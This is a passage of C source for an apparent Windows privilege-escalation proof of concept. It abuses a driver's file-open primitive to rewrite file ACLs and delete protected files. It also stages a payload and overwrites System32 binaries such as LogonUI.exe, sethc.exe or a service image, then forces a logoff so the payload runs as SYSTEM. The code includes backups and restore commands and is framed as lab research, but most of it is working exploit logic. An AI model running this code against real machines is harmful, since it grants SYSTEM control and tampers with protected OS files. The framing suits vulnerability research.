    if (!*buf) { CloseHandle(f); return FALSE; }
    if (!ReadFile(f, *buf, (DWORD)sz.QuadPart, &got, NULL) || got != (DWORD)sz.QuadPart) {
        free(*buf); *buf = NULL; CloseHandle(f); return FALSE;
    }
    *len = got;
    CloseHandle(f);
    return TRUE;
}

static void acl_backup_path(LPCWSTR path, WCHAR *full, DWORD cch)
{
    WCHAR name[600];
    flat_name(path, name, 600);
    lstrcpyn(full, g_backupDir, cch - 16);
    lstrcat(full, L"\\");
    lstrcat(full, name);                       /* ...<flattened path>.bak */
    lstrcat(full, L"l");                       /* ACL copies are .bakl */
}

static int mode_takeown(DV *dv, LPCWSTR path, BOOL revert)
{
    HANDLE h;
    PSECURITY_DESCRIPTOR psd = NULL;
    PACL oldDacl = NULL, newDacl = NULL, savedDacl = NULL;
    WCHAR full[1024];
    BYTE *blob = NULL, *newBlob = NULL;
    DWORD blobLen = 0, newBlobLen = 0;
    PSID sid, keep = NULL;
    EXPLICIT_ACCESS ea;
    int rc = 2;

    acl_backup_path(path, full, 1024);

    if (revert) {
        if (!read_blob(full, &newBlob, &newBlobLen)) {
            wzprintf(L"[-] no saved ACL for %s (%s)\n", path, full);
            return 2;
        }
        savedDacl = (PACL)newBlob;
        h = dv_open_path(dv, path, READ_CONTROL | WRITE_DAC, DV_SHARE_ALL);
        if (h == INVALID_HANDLE_VALUE) { free(newBlob); return 2; }
        if (SetSecurityInfo(h, SE_FILE_OBJECT,
                            DACL_SECURITY_INFORMATION | UNPROTECTED_DACL_SECURITY_INFORMATION,
                            NULL, NULL, savedDacl, NULL)) {
            wzprintf(L"[+] original DACL put back on %s\n", path);
            rc = 0;
        } else {
            errprint("SetSecurityInfo(restore)");
        }
        CloseHandle(h);
        free(newBlob);
        return rc;
    }

    baseline_open(path, WRITE_DAC);
    sid = self_sid(&keep);
    if (!sid) return 2;

    h = dv_open_path(dv, path, READ_CONTROL | WRITE_DAC, DV_SHARE_ALL);
    if (h == INVALID_HANDLE_VALUE) { free(keep); return 2; }
    h_report(L"READ_CONTROL|WRITE_DAC handle", h);

    if (!GetSecurityInfo(h, SE_FILE_OBJECT, OWNER_SECURITY_INFORMATION |
                         GROUP_SECURITY_INFORMATION | DACL_SECURITY_INFORMATION,
                         NULL, NULL, &oldDacl, NULL, &psd)) {
        errprint("GetSecurityInfo");
        goto out;
    }
    if (dacl_to_blob(oldDacl, &blob, &blobLen)) {
        WCHAR aclFile[1024];
        lstrcpyn(aclFile, full, 1023);
        lstrcpyn(aclFile, full, 1023);        /* acl_backup_path() named it .bakl already */
        if (write_blob(aclFile, blob, blobLen))
            wzprintf(L"[+] original %lu-byte DACL saved next to the content backups\n", blobLen);
    }

    memset(&ea, 0, sizeof(ea));
    ea.grfAccessPermissions = GENERIC_ALL;
    ea.grfAccessMode = GRANT_ACCESS;
    ea.grfInheritance = 0;                    /* the file itself, nothing inherited */
    ea.Trustee.TrusteeForm = TRUSTEE_IS_SID;
    ea.Trustee.ptstrName = (LPWSTR)sid;

    if (SetEntriesInAclW(1, &ea, oldDacl, &newDacl) != ERROR_SUCCESS) {
        errprint("SetEntriesInAclW");
        goto out;
    }
    if (SetSecurityInfo(h, SE_FILE_OBJECT,
                        DACL_SECURITY_INFORMATION | PROTECTED_DACL_SECURITY_INFORMATION,
                        NULL, NULL, newDacl, NULL) != ERROR_SUCCESS) {
        errprint("SetSecurityInfo");
        goto out;
    }
    wzprintf(L"[+] DACL of %s now grants this account GENERIC_ALL, no privilege check "
             L"was involved\n", path);

    {
        HANDLE probe = CreateFileW(path, GENERIC_READ | GENERIC_WRITE, DV_SHARE_ALL,
                                  NULL, OPEN_EXISTING, 0, NULL);
        if (probe != INVALID_HANDLE_VALUE) {
            printf("[+] verified: an ordinary CreateFileW of the same path now succeeds\n");
            CloseHandle(probe);
            rc = 0;
        } else {
            errprint("verify CreateFileW");
            rc = 3;
        }
    }
    wzprintf(L"[!] undo with:  lpe takeown \"%s\" --revert\n", path);

out:
    if (psd) LocalFree(psd);
    if (newDacl) LocalFree(newDacl);
    free(blob);
    free(keep);
    CloseHandle(h);
    return rc;
}

/* ---- delete: the one thing the symlink trick cannot be blamed for --------------- */
static int mode_delete(DV *dv, LPCWSTR path)
{
    HANDLE h;
    MY_DISP d;
    BOOL ok;

    if (GetFileAttributesW(path) == INVALID_FILE_ATTRIBUTES) {
        wzprintf(L"[-] %s does not exist\n", path);
        return 2;
    }
    h = dv_open_path(dv, path, DELETE | FILE_READ_ATTRIBUTES, DV_SHARE_ALL);
    if (h == INVALID_HANDLE_VALUE)
        return 2;
    h_report(L"DELETE handle", h);
    backup_store(path, h);

    d.DeleteOnClose = TRUE;
    ok = SetFileInformationByHandle(h, FHB_DISPOSITION, &d, sizeof(d));
    wzprintf(L"[+] FileDispositionInformation on the bypassed handle of %s -> %s (%lu)\n",
             path, ok ? L"accepted" : L"rejected", GetLastError());
    CloseHandle(h);                          /* deletion happens here */
    Sleep(200);
    if (GetFileAttributesW(path) == INVALID_FILE_ATTRIBUTES) {
        wzprintf(L"[+] %s is GONE - deleted by a user the DACL never allows to delete\n", path);
        wzprintf(L"    content copy: see .\\backup ; ACL/metadata are not recoverable\n");
        return 0;
    }
    wzprintf(L"[-] the file is still there (parent directory FILE_DELETE_CHILD is still "
             L"enforced)\n");
    return 2;
}

/* =====================================================================================
 *  6. payload staging
 * ===================================================================================== */

#ifdef HAVE_BUILTIN_PAYLOAD
#  include "payload.h"                 /* xxd -i: payload_exe[], payload_exe_len */
#  define g_payload     payload_exe
#  define g_payload_len payload_exe_len
#endif

static WCHAR g_payloadPath[1024];

/* Drop the payload where SYSTEM will be able to read it. %PUBLIC% and C:\Windows\Temp
 * are both world-writable and world-readable, and no exploit is needed for this part -
 * the point of the PoC is what happens to files this account may not touch. */
static int stage_payload(LPCWSTR override, LPCWSTR preferred)
{
    HANDLE src, dst;
    BYTE buf[65536];
    DWORD got = 0;
    LPCWSTR from = NULL;

    g_payloadPath[0] = 0;
#ifdef HAVE_BUILTIN_PAYLOAD
    if (!override) {
        lstrcpyn(g_payloadPath, preferred, 1023);
        src = CreateFileW(g_payloadPath, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS,
                          FILE_ATTRIBUTE_NORMAL, NULL);
        if (src == INVALID_HANDLE_VALUE) { errprint("CreateFileW(payload)"); return 2; }
        {
            DWORD put = 0, n = 0;
            while (put < (DWORD)g_payload_len) {
                if (!WriteFile(src, g_payload + put, (DWORD)g_payload_len - put, &n, NULL) || !n)
                    break;
                put += n;
            }
        }
        CloseHandle(src);
        wzprintf(L"[+] built-in payload (%u bytes) staged at %s\n",
                 (unsigned)g_payload_len, g_payloadPath);
        return 0;
    }
#endif
    if (!override) {
        printf("[-] this build has no payload compiled in; pass --payload <exe> or run build.sh\n");
        return 2;
    }
    from = override;
    src = CreateFileW(from, GENERIC_READ, DV_SHARE_ALL, NULL, OPEN_EXISTING, 0, NULL);
    if (src == INVALID_HANDLE_VALUE) { errprint("CreateFileW(payload source)"); return 2; }
    lstrcpyn(g_payloadPath, preferred, 1023);
    dst = CreateFileW(g_payloadPath, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS,
                      FILE_ATTRIBUTE_NORMAL, NULL);
    if (dst == INVALID_HANDLE_VALUE) { CloseHandle(src); errprint("CreateFileW(payload dst)"); return 2; }
    while (ReadFile(src, buf, sizeof(buf), &got, NULL) && got) {
        DWORD put = 0;
        while (put < got) {
            DWORD n = 0;
            if (!WriteFile(dst, buf + put, got - put, &n, NULL) || !n) goto fail;
            put += n;
        }
    }
    CloseHandle(dst);
    CloseHandle(src);
    wzprintf(L"[+] payload staged at %s\n", g_payloadPath);
    return 0;
fail:
    CloseHandle(dst);
    CloseHandle(src);
    printf("[-] staging failed\n");
    return 2;
}

/* =====================================================================================
 *  7. escalation to SYSTEM: replace a System32 executable, trigger it with a logoff
 * =====================================================================================
 *  Same primitive, new target. Instead of borrowing a task definition we overwrite one of
 *  the executables that the logon screen itself starts, as NT AUTHORITY\SYSTEM, before any
 *  user has logged on:
 *
 *      replace C:\Windows\System32\LogonUI.exe with our image  ->  log off
 *      ->  Winlogon starts "LogonUI.exe" again  ->  our code, SYSTEM, on the logon desktop
 *
 *  LogonUI.exe is the default because a logoff is a reliable, immediate trigger: Winlogon
 *  tears the credential UI down and starts it again the moment the session goes back to the
 *  logon screen, and it does that without any user action. sethc / utilman / magnify / osk
 *  are the classic alternatives - they need somebody to press Shift five times or click the
 *  Ease of Access button, so they are better targets when you cannot log anybody off.
 *
 *  The replacement image puts the genuine binary back on its own as its last act, because a
 *  LogonUI.exe that does not come back means nobody can log in. It can only do that if it
 *  can find the original, so the original is written to C:\Windows\Temp under the exact
 *  name the image looks for, on top of the ordinary backup in .\backup.
 *
 *  One asymmetry shapes both halves of this, and it is worth understanding before reading
 *  the code: the primitive overwrites an existing file and cannot create one (CreateOptions
 *  pins the create to FILE_OPEN on a non-directory), and a *loaded* image cannot be written
 *  into by anybody because the loader maps it without FILE_SHARE_WRITE. So the loader, which
 *  is not the image, overwrites in place; and the payload, which *is* the running image,
 *  restores itself by renaming its own file aside - DELETE sharing allows that - and creating
 *  a fresh file of the original name with the original bytes.
 *
 *  This is the most destructive mode in the tool. Two copies of the genuine image are made,
 *  the write is read back before anything is triggered, the logoff is counted down so Ctrl+C
 *  aborts it, and `restore <path>` undoes it afterwards.
 * ===================================================================================== */

static BOOL file_exists(LPCWSTR p)
{
    return GetFileAttributesW(p) != INVALID_FILE_ATTRIBUTES;
}

static void dump_file(LPCWSTR path)
{
    HANDLE f = CreateFileW(path, GENERIC_READ, DV_SHARE_ALL, NULL, OPEN_EXISTING, 0, NULL);
    BYTE buf[4096];
    DWORD got = 0;

    wzprintf(L"\n--- %s ---\n", path);
    if (f == INVALID_HANDLE_VALUE) { wzprintf(L"[-] cannot read %s\n", path); return; }
    while (ReadFile(f, buf, sizeof(buf) - 1, &got, NULL) && got) {
        buf[got] = 0;
        fwrite(buf, 1, got, stdout);
    }
    CloseHandle(f);
    fflush(stdout);
}

/* Some of these images are running when we get here. The driver asked for DELETE sharing,
 * so our own open can still succeed while a write would be refused; this is only about
 * waiting for something else to let go, so keep it short. */
static BOOL wait_for_write(LPCWSTR path, int seconds)
{
    int i;

    for (i = 0; i < seconds; i++) {
        HANDLE h = CreateFileW(path, GENERIC_WRITE, DV_SHARE_ALL, NULL, OPEN_EXISTING, 0, NULL);
        if (h != INVALID_HANDLE_VALUE) { CloseHandle(h); return TRUE; }
        if (i == 0)
            wzprintf(L"[.] waiting up to %d s for %s to stop being busy\n", seconds, path);
        Sleep(1000);
    }
    return FALSE;
}

/* the executables the logon screen starts - every one of them is owned by
 * NT SERVICE\TrustedInstaller or NT AUTHORITY\SYSTEM and is not writable by Administrators */
static const WCHAR *const EXE_TARGETS[][2] = {
    { L"logonui", L"C:\\Windows\\System32\\LogonUI.exe"  },   /* logoff restarts it */
    { L"sethc",   L"C:\\Windows\\System32\\sethc.exe"    },   /* Shift x5            */
    { L"utilman", L"C:\\Windows\\System32\\utilman.exe"  },   /* Ease of Access      */
    { L"magnify", L"C:\\Windows\\System32\\magnify.exe"  },   /* magnifier           */
    { L"osk",     L"C:\\Windows\\System32\\osk.exe"       },  /* on-screen keyboard  */
};
static const DWORD EXE_TARGET_COUNT = sizeof(EXE_TARGETS) / sizeof(EXE_TARGETS[0]);

static void base_name_of(LPCWSTR path, WCHAR *out, DWORD cch)
{
    LPCWSTR s = wcsrchr(path, L'\\');
    lstrcpyn(out, s ? s + 1 : path, (int)cch);
}

/* logonui|sethc|... | an absolute path | a path under the Windows directory */
static BOOL resolve_exe_target(LPCWSTR want, WCHAR *out, DWORD cch)
{
    WCHAR win[1024];
    DWORD i;

    out[0] = 0;
    if (!want || !want[0] || _wcsicmp(want, L"logonui") == 0) {
        lstrcpyn(out, EXE_TARGETS[0][1], (int)cch);
        return TRUE;
    }
    for (i = 0; i < EXE_TARGET_COUNT; i++) {
        if (_wcsicmp(want, EXE_TARGETS[i][0]) == 0) {
            lstrcpyn(out, EXE_TARGETS[i][1], (int)cch);
            return TRUE;
        }
    }
    if (want[1] == L':' && (want[2] == L'\\' || want[2] == L'/')) {
        lstrcpyn(out, want, (int)cch);
        return TRUE;
    }
    if (want[0] == L'\\' && want[1] != L'\\') {                /* \\System32\\foo.exe */
        if (!GetWindowsDirectoryW(win, 1024)) return FALSE;
        lstrcpyn(out, win, (int)cch);
        lstrcat(out, want);
        return TRUE;
    }
    wzprintf(L"[-] '--target %s' is neither a known name (logonui|sethc|utilman|magnify|osk)\n"
             L"    nor a path; a path is absolute or starts with \\Windows\\ or \\System32\\\n", want);
    return FALSE;
}

/* The image we write looks for C:\Windows\Temp\dvdfab-replace-<its own name>.bak, so this
 * has to produce exactly that name. Without it the replacement cannot restore the genuine
 * binary by itself, which is the difference between a PoC and a broken lab machine. */
static BOOL stage_original_copy(LPCWSTR target, const BYTE *orig, DWORD len,
                                WCHAR *stageOut, DWORD cchStage)
{
    WCHAR stage[1200], base[260];
    HANDLE f;
    DWORD put = 0, i;

    base_name_of(target, base, 260);
    for (i = 0; i < STAGE_DIR_COUNT; i++) {
        lstrcpyn(stage, STAGE_DIRS[i], 1200);
        lstrcat(stage, STAGE_PREFIX);
        lstrcat(stage, base);
        lstrcat(stage, STAGE_SUFFIX);

        f = CreateFileW(stage, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
        if (f == INVALID_HANDLE_VALUE) {
            wzprintf(L"[.] %s would not take the staged copy (%lu), trying the next place\n",
                     STAGE_DIRS[i], GetLastError());
            continue;
        }
        put = 0;
        while (put < len) {
            DWORD n = 0;
            if (!WriteFile(f, orig + put, len - put, &n, NULL) || n == 0) {
                CloseHandle(f);
                DeleteFileW(stage);
                printf("[-] the staged copy failed at byte %lu\n", put);
                put = 0;
                break;
            }
            put += n;
        }
        CloseHandle(f);
        if (put == len) {
            if (stageOut) lstrcpyn(stageOut, stage, (int)cchStage);
            wzprintf(L"[+] staged for self-restore : %s  (%lu bytes)\n", stage, len);
            return TRUE;
        }
    }
    wzprintf(L"[-] the original could not be staged anywhere the replacement image can read\n");
    return FALSE;
}

static void owner_of(HANDLE h)
{
    PSECURITY_DESCRIPTOR sd = NULL;
    PSID owner = NULL;
    WCHAR name[256], dom[256];
    DWORD cbN = 256, cbD = 256, use = 0;
    DWORD rv = GetSecurityInfo(h, SE_FILE_OBJECT, OWNER_SECURITY_INFORMATION,
                              &owner, NULL, NULL, NULL, &sd);

    if (rv != ERROR_SUCCESS || !owner) {
        /* reading the owner needs READ_CONTROL, which the driver happily handed us along
         * with the write access, so a failure here is worth seeing rather than hiding */
        wzprintf(L"[.] owner             : could not be read (%lu)\n", rv);
        return;
    }
    if (LookupAccountSidW(NULL, owner, name, &cbN, dom, &cbD, (PSID_NAME_USE)&use))
        wzprintf(L"[.] owner             : %s\\%s\n", dom, name);
    else
        wzprintf(L"[.] owner             : (sid not resolvable)\n");
    LocalFree(sd);
}

/* Replacing the binary an interactive login depends on is not something to do carelessly,
 * so the logoff is counted down and needs to be let go of. */
static int trigger_logoff(int delaySec)
{
    int i;

    wzprintf(L"\n[!] logging this machine OFF in %d s. Ctrl+C now to abort and stay in.\n",
             delaySec > 0 ? delaySec : 1);
    printf("    (the replacement is already on disk: aborting the logoff does not undo it,\n"
           "     `restore <path>` does - the exact command is printed above)\n");
    fflush(stdout);
    for (i = delaySec; i > 0; i--) {
        wzprintf(L"    %d ...\n", i);
        fflush(stdout);
        Sleep(1000);
    }
    if (!ExitWindowsEx(EWX_LOGOFF | EWX_FORCEIFHUNG, 0)) {
        wzprintf(L"[-] ExitWindowsEx failed (%lu)\n", GetLastError());
        printf("    that privilege is usually held anyway; log off by hand instead, the image\n"
               "    is already replaced, so a logoff is all that is needed.\n");
        return 4;
    }
    wzprintf(L"[+] logoff requested: the replacement image runs as the logon UI comes back\n");
    return 0;
}

static int mode_replace(DV *dv, LPCWSTR target, LPCWSTR payloadOverride,
                        BOOL doLogoff, int delaySec)
{
    HANDLE h, src = INVALID_HANDLE_VALUE;
    BYTE *orig = NULL, *pl = NULL;
    const BYTE *plBytes = NULL;
    DWORD origLen = 0, plLen = 0, rc = 2;
    WCHAR stage[1200];
    ULONGLONG size;
    BOOL wrote = FALSE;

    stage[0] = 0;
    wzprintf(L"\n=== replacing %s ===\n", target);

    /* show, do not assert: what this account can do to that file without the driver */
    baseline_open(target, GENERIC_READ);
    baseline_open(target, GENERIC_WRITE);

    /* ---- 1. what is there now, and can we read it? ----------------------------- */
    h = dv_open_path(dv, target, FILE_READ_DATA | FILE_READ_ATTRIBUTES | READ_CONTROL,
                     DV_SHARE_ALL);
    if (h == INVALID_HANDLE_VALUE) {
        if (!file_exists(target))
            wzprintf(L"[-] %s does not exist. This mode only replaces an existing image: with\n"
                     L"    nothing to put back afterwards there is no safe version of that.\n", target);
        else
            wzprintf(L"[-] the primitive could not read the target, so the escalation cannot be\n"
                     L"    made recoverable and nothing will be written.\n");
        return 2;
    }
    h_report(L"the target, through the driver", h);
    owner_of(h);
    size = h_size(h);
    if (size == 0 || size > 512ull * 1024 * 1024) {
        wzprintf(L"[-] %llu bytes is not a believable image size\n", size);
        CloseHandle(h);
        return 2;
    }
    origLen = (DWORD)size;
    orig = (BYTE *)malloc(origLen);
    if (!orig || !rd_at(h, 0, orig, origLen, NULL)) {
        wzprintf(L"[-] the current content could not be read into memory\n");
        CloseHandle(h);
        free(orig);
        return 2;
    }
    CloseHandle(h);
    wzprintf(L"[+] the genuine image is in memory (%lu bytes)\n", origLen);

    /* ---- 2. two copies of it, before anything is touched ----------------------- */
    h = dv_open_path(dv, target, FILE_READ_DATA, DV_SHARE_ALL);
    if (h != INVALID_HANDLE_VALUE) {
        backup_store(target, h);
        CloseHandle(h);
    }
    if (!backup_find(target, stage, 1200)) {                      /* reuse the buffer */
        wzprintf(L"[-] no backup was made; refusing to modify %s\n", target);
        free(orig);
        return 2;
    }
    if (!stage_original_copy(target, orig, origLen, stage, 1200)) {
        free(orig);
        return 2;
    }

    /* ---- 3. what we are going to write ---------------------------------------- */
#ifdef HAVE_BUILTIN_PAYLOAD
    if (!payloadOverride) {
        plBytes = g_payload;
        plLen = (DWORD)g_payload_len;
        wzprintf(L"[+] replacement image : the built-in payload (%lu bytes)\n", plLen);
    } else
#endif
    {
        src = CreateFileW(payloadOverride, GENERIC_READ, DV_SHARE_ALL, NULL, OPEN_EXISTING,
                          0, NULL);
        if (src == INVALID_HANDLE_VALUE) {
            errprint("CreateFileW(payload)");
            free(orig);
            return 2;
        }
        size = h_size(src);
        if (size == 0 || size > 512ull * 1024 * 1024) {
            wzprintf(L"[-] %s is %llu bytes, which is not a believable image size\n",
                     payloadOverride, size);
            CloseHandle(src);
            free(orig);
            return 2;
        }
        plLen = (DWORD)size;
        pl = (BYTE *)malloc(plLen);
        if (!pl || !rd_at(src, 0, pl, plLen, NULL)) {
            wzprintf(L"[-] the payload could not be read\n");
            CloseHandle(src);
            free(orig);
            free(pl);
            return 2;
        }
        CloseHandle(src);
        plBytes = pl;
        wzprintf(L"[+] replacement image : %s (%lu bytes)\n", payloadOverride, plLen);
    }
    if (plLen < 0x100 || memcmp(plBytes, "MZ", 2) != 0)
        wzprintf(L"[!] the replacement does not look like an executable (no MZ header);\n"
                 L"    Winlogon will fail to start it and the logon screen will not appear\n");

    /* ---- 4. overwrite it ------------------------------------------------------ */
    h = dv_open_path(dv, target, FILE_WRITE_DATA | FILE_WRITE_ATTRIBUTES, DV_SHARE_ALL);
    if (h == INVALID_HANDLE_VALUE) {
        wzprintf(L"[-] the primitive could not open the target for writing (%lu)\n",
                 GetLastError());
        if (wait_for_write(target, 3))
            h = dv_open_path(dv, target, FILE_WRITE_DATA | FILE_WRITE_ATTRIBUTES, DV_SHARE_ALL);
        if (h == INVALID_HANDLE_VALUE) {
            printf("    the object manager refused the write. This is not a sharing problem - the\n"
                   "    driver opens with DELETE sharing - so either the path is wrong, the driver\n"
                   "    is not the assessed build, or a filter driver is refusing the create.\n"
                   "    `check` and `volume` say whether the primitive itself is live.\n");
            free(orig);
            free(pl);
            return 2;
        }
    }
    if (!wr_at(h, 0, plBytes, plLen)) {
        errprint("WriteFile(replacement)");
        wzprintf(L"[-] the write itself failed. The likeliest reason is that the image is\n"
                 L"    *loaded*: LogonUI.exe runs whenever the machine is sitting at the logon\n"
                 L"    screen, and a loaded image cannot be written into by anybody, not even\n"
                 L"    through this bypass - only renamed. Sign in first (LogonUI is not running\n"
                 L"    in a logged-in session) and run this again; a logoff then brings it back.\n"
                 L"    The file is still the original, possibly with our bytes in the first %lu\n"
                 L"    of it: `restore \"%s\"` puts it back either way.\n", plLen, target);
        CloseHandle(h);
        free(orig);
        free(pl);
        return 2;
    }
    /* our image is smaller than the one it replaces; the tail beyond the new EOF would
     * still be original bytes, which a loader never reads but which makes the size lie */
    {
        LARGE_INTEGER li;
        li.QuadPart = plLen;
        if (!SetFilePointerEx(h, li, NULL, FILE_BEGIN) || !SetEndOfFile(h))
            wzprintf(L"[!] SetEndOfFile(%lu) failed (%lu); the tail of the original is still on\n"
                     L"    disk past the new end of file, which no loader will look at\n",
                     plLen, GetLastError());
    }
    wrote = TRUE;
    CloseHandle(h);

    /* ---- 5. read it back, the way a skeptic would ----------------------------- */
    h = dv_open_path(dv, target, FILE_READ_DATA, DV_SHARE_ALL);
    if (h == INVALID_HANDLE_VALUE) {
        wzprintf(L"[-] the target could not be reopened to verify it (%lu)\n", GetLastError());
        rc = 3;
    } else {
        BYTE *back = (BYTE *)malloc(plLen);
        size = h_size(h);
        if (size != (ULONGLONG)plLen)
            wzprintf(L"[!] the file is %llu bytes, expected %lu\n", size, plLen);
        if (!back || !rd_at(h, 0, back, plLen, NULL) || memcmp(back, plBytes, plLen) != 0)
            wzprintf(L"[!] the content did not read back identically - do not trigger this\n"
                     L"    until you know why\n");
        else
            wzprintf(L"[+] read back through the primitive: %s is our image now (%lu bytes)\n",
                     target, plLen);
        free(back);
        CloseHandle(h);
        rc = 0;
    }

    /* ---- 6. what happens next, and how to undo it ----------------------------- */
    wzprintf(L"\n--- what happens next ---\n"
             L"  1. %s is our image: %lu bytes in place of %lu\n", target, plLen, origLen);
    wzprintf(L"  2. Winlogon starts that file as NT AUTHORITY\\SYSTEM on the logon desktop\n");
    wzprintf(L"  3. it writes %s, gives you cmd.exe on that desktop, then puts the\n"
             L"     genuine image back from %s and starts the real logon UI again\n",
             PROOF_PATH, stage);
    wzprintf(L"\n  to undo it from any elevated shell:\n");
    wzprintf(L"      lpe restore \"%s\"\n", target);
    wzprintf(L"  the copies on disk are %s\n"
             L"  and          %s\n", g_backupDir, stage);
    wzprintf(L"\n  before you trigger this, two things are worth knowing:\n"
             L"    * the replacement is an UNSIGNED image standing in for a signed Microsoft\n"
             L"      binary. If Smart App Control or a WDAC policy is enforcing on this machine\n"
             L"      it will not start, and then the logon screen simply never appears. Run\n"
             L"      payload.exe once as an ordinary user first: if Windows lets it run,\n"
             L"      the replacement will run too.\n"
             L"    * if it does get stuck, an elevated shell anywhere on the box still works:\n"
             L"      lpe restore \"%s\"  - or the same from Safe Mode / offline\n", target);

    free(orig);
    free(pl);
    if (rc != 0) return rc;
    if (!wrote) return rc;

    if (!doLogoff) {
        wzprintf(L"\n[.] nothing was triggered. Log off by hand, or run the same command again\n"
                 L"    without --no-logoff, when you are ready to see it.\n");
        return 0;
    }
    return trigger_logoff(delaySec);
}

/* The evidence the replacement image leaves behind, and whether the target is still ours. */
static int mode_verify(DV *dv, LPCWSTR target)
{
    HANDLE f;
    BYTE *buf;
    DWORD got = 0;
    int rc = 0;

    wzprintf(L"=== %s ===\n", PROOF_PATH);
    f = CreateFileW(PROOF_PATH, GENERIC_READ, DV_SHARE_ALL, NULL, OPEN_EXISTING, 0, NULL);
    if (f == INVALID_HANDLE_VALUE) {
        wzprintf(L"[-] it is not there (%lu): the replaced image has not run yet\n",
                 GetLastError());
        rc = 2;
    } else {
        ULONGLONG sz = h_size(f);
        buf = (BYTE *)malloc((size_t)sz + 1);
        if (buf && ReadFile(f, buf, (DWORD)sz, &got, NULL) && got == (DWORD)sz) {
            buf[got] = 0;
            printf("%s\n", (char *)buf);
        } else {
            wzprintf(L"[-] it could not be read\n");
            rc = 2;
        }
        free(buf);
        CloseHandle(f);
    }

    /* is the target still our image, or has the self-restore already happened? */
    {
        WCHAR path[1024];
        HANDLE h;
        BYTE *head = NULL;
        DWORD want = 0;

        if (!resolve_exe_target(target, path, 1024)) return rc ? rc : 2;
        wzprintf(L"\n=== %s ===\n", path);
        h = dv_open_path(dv, path, FILE_READ_DATA, DV_SHARE_ALL);
        if (h == INVALID_HANDLE_VALUE) {
            wzprintf(L"[-] not even the driver could read it (%lu)\n", GetLastError());
            return rc ? rc : 2;
        }
#ifdef HAVE_BUILTIN_PAYLOAD
        want = (DWORD)g_payload_len;
#else
        want = 4096;
#endif
        if (want > 1u << 20) want = 1u << 20;
        head = (BYTE *)malloc(want);
        if (head && rd_at(h, 0, head, want, NULL)) {
            ULONGLONG size = h_size(h);
            BOOL same = FALSE;
#ifdef HAVE_BUILTIN_PAYLOAD
            same = size == (ULONGLONG)g_payload_len &&
                   memcmp(head, g_payload, want) == 0;
#endif
            wzprintf(L"[.] end of file : %llu bytes\n", size);
            if (same)
                wzprintf(L"[!] this is still the replacement image: the genuine one has not been\n"
                         L"    put back yet, so the logon screen is ours\n");
            else
                wzprintf(L"[.] the first %lu bytes are not the built-in payload: either the image\n"
                         L"    restored itself, which is what it is supposed to do, or it never\n"
                         L"    ran. The proof file above says which.\n");
            wzprintf(L"[.] first bytes : %c%c / %02X %02X %02X %02X\n",
                     head[0] ? head[0] : '?', head[1] ? head[1] : '?',
                     head[0], head[1], head[2], head[3]);
        } else {
            wzprintf(L"[-] it could not be read through the primitive\n");
        }
        free(head);
        CloseHandle(h);
    }
    return rc;
}

/* =====================================================================================
 *  8. escalation through a service binary
 * =====================================================================================
 *  Same primitive, different target: whatever the service image runs is replaced by our
 *  payload. Starting or restarting a service needs SERVICE_START / SERVICE_STOP on the
 *  service *object*, which a standard token does not have, so this mode is for the two
 *  lab situations where it does apply: an account that was granted control of a service,
 *  or a service whose binary is writable-through-this-bypass and simply needs a reboot.
 *  Everything is backed up and put back.
 * ===================================================================================*/

static int mode_svc(DV *dv, LPCWSTR name, LPCWSTR payload, BOOL tryStart, int waitSec)
{
    SC_HANDLE scm, svc;
    LPQUERY_SERVICE_CONFIGW cfg = NULL;
    DWORD need = 0, cb = 0;
    WCHAR exe[1024], proof[1024], *q;
    HANDLE h, pl;
    ULONGLONG plSize = 0, oldSize = 0;
    BYTE *plbuf = NULL;
    int rc = 2;
    int started = 0;

    if (!file_exists(payload)) {
        wzprintf(L"[-] payload %s not found\n", payload);
        return 2;
    }
    scm = OpenSCManagerW(NULL, NULL, SC_MANAGER_CONNECT);
    if (!scm) { errprint("OpenSCManagerW"); return 2; }

    svc = OpenServiceW(scm, name,
                       SERVICE_QUERY_CONFIG | SERVICE_QUERY_STATUS |
                       SERVICE_START | SERVICE_STOP);
    if (!svc) {
        DWORD e = GetLastError();
        wzprintf(L"[-] OpenServiceW(%s) failed: %lu\n", name, e);
        if (e == ERROR_SERVICE_DOES_NOT_EXIST)
            printf("    enumerate names with:  sc query type= all\n");
        CloseServiceHandle(scm);
        return 2;
    }
    /* QueryServiceConfig has no info-level argument: probe, allocate, re-query. */
    QueryServiceConfigW(svc, NULL, 0, &need);
    if (GetLastError() != ERROR_MORE_DATA && need == 0) {
        errprint("QueryServiceConfigW");
        goto out;
    }
    cfg = (LPQUERY_SERVICE_CONFIGW)malloc(need);
    if (!cfg) goto out;
    if (!QueryServiceConfigW(svc, cfg, need, &need)) {
        errprint("QueryServiceConfigW");
        goto out;
    }
    lstrcpyn(exe, cfg->lpBinaryPathName, 1024);
    wzprintf(L"[.] service %s image path: %s\n", name, exe);

    /* peel the command line down to the image */
    if (exe[0] == L'"') {
        q = wcschr(exe + 1, L'"');
        if (q) *q = 0;
        memmove(exe, exe + 1, (wcslen(exe) + 1) * sizeof(WCHAR));
    } else if ((q = wcschr(exe, L' ')) != NULL) {
        WCHAR alt[1024];
        lstrcpyn(alt, exe, 1024);
        *q = 0;
        if (GetFileAttributesW(exe) == INVALID_FILE_ATTRIBUTES)
            lstrcpyn(exe, alt, 1024);              /* the space was part of the path */
    }
    wzprintf(L"[.] image: %s\n", exe);

    pl = CreateFileW(payload, GENERIC_READ, DV_SHARE_ALL, NULL, OPEN_EXISTING, 0, NULL);
    if (pl == INVALID_HANDLE_VALUE) { errprint("payload"); goto out; }
    plSize = h_size(pl);
    plbuf = (BYTE *)malloc((size_t)(plSize + 1));
    if (!plbuf || !ReadFile(pl, plbuf, (DWORD)plSize, &cb, NULL) || cb != (DWORD)plSize) {
        printf("[-] could not read the payload\n");
        CloseHandle(pl);
        goto out;
    }
    CloseHandle(pl);

    h = dv_open_path(dv, exe, FILE_READ_DATA | FILE_WRITE_DATA, DV_SHARE_ALL);
    if (h == INVALID_HANDLE_VALUE) goto out;
    h_report(L"read+write handle on the service image", h);
    oldSize = h_size(h);
    if (!backup_store(exe, h)) { CloseHandle(h); goto out; }

    /* The payload writes its evidence to one fixed, world-readable path, so that is the
     * file to watch here: delete it now and its reappearance means the replaced image ran. */
    lstrcpyn(proof, PROOF_PATH, 1024);
    if (file_exists(proof)) {
        wzprintf(L"[.] removing the previous %s so its reappearance means something\n", proof);
        if (!DeleteFileW(proof))
            wzprintf(L"[!] it could not be deleted (%lu): the wait below may return at once\n",
                     GetLastError());
    }

